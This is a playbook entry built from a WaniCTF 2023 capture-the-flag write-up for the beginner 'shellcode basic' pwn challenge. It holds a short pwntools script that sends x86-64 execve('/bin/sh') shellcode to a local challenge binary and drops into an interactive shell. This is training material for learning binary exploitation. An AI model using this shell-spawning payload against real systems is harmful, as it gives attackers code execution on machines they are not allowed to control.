# 04. shellcode basic

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-10C0017D5E1FA0F3`
> Repository: wani-hackase/wanictf2023-writeup
> Original path: pwn/shell_basic/README.md
> Source: https://github.com/wani-hackase/wanictf2023-writeup/blob/39978054d5e1d7682d79daf8da2ffa1b2cf059cb/pwn/shell_basic/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** Unknown
**Difficulty:** 

## Description

What is Shellcode? nc shell-basic-pwn.wanictf.org 9004

## Concept

What is Shellcode? nc shell-basic-pwn.wanictf.org 9004

## Objective

Reproduce the documented solution for 04. shellcode basic and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1

## Tools

netcat, pwntools, gdb, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```text
from pwn import *

pc = process("../file/chall")
# gdb.attach(pc,"break *0x40122b")
# pc.interactive()
shell_code = b"\x48\x31\xff\x48\x31\xf6\x48\x31\xd2\x48\x31\xc0\x50\x48\xbb\x2f\x62\x69\x6e\x2f\x2f\x73\x68\x53\x48\x89\xe7\xb0\x3b\x0f\x05"
# pc.interactive()
pc.sendline(shell_code)
pc.interactive()
```

## Source

- Repository: `wani-hackase/wanictf2023-writeup`
- Path: `pwn/shell_basic/README.md`
- Commit: `39978054d5e1d7682d79daf8da2ffa1b2cf059cb`
- URL: https://github.com/wani-hackase/wanictf2023-writeup/blob/39978054d5e1d7682d79daf8da2ffa1b2cf059cb/pwn/shell_basic/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
